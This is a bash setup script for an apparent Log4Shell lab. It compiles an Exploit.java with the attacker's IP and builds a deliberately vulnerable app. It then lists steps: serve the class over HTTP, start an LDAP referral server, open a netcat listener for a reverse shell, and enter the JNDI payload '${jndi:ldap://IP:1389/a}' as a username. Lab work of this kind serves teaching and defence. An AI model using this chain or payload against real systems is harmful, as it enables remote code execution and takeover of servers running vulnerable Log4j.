#!/bin/bash
set -e

IP="${1:?Usage: ./setup.sh <YOUR_IP>}"

echo "[*] Attacker IP: $IP"

# Generate Exploit.java with the correct IP
sed "s/ATTACKER_IP/$IP/" attacker/Exploit.java > /tmp/Exploit.java

# Compile for Java 8 using Docker
echo "[*] Compiling Exploit.class (Java 8)..."
docker run --rm -v /tmp:/work -w /work eclipse-temurin:8-jdk javac Exploit.java
cp /tmp/Exploit.class attacker/Exploit.class

# Build vulnerable app
echo "[*] Building vulnerable-app container..."
docker compose build --quiet

echo ""
echo "=== Ready ==="
echo ""
echo "1. docker compose up"
echo "2. cd attacker && python3 -m http.server 8888 &"
echo "   python3 ldap_server.py \"http://$IP:8888/\" \"Exploit\" 1389"
echo "3. nc -lvnp 9999"
echo "4. Open http://localhost:8080"
echo "   Username: \${jndi:ldap://$IP:1389/a}"
echo ""
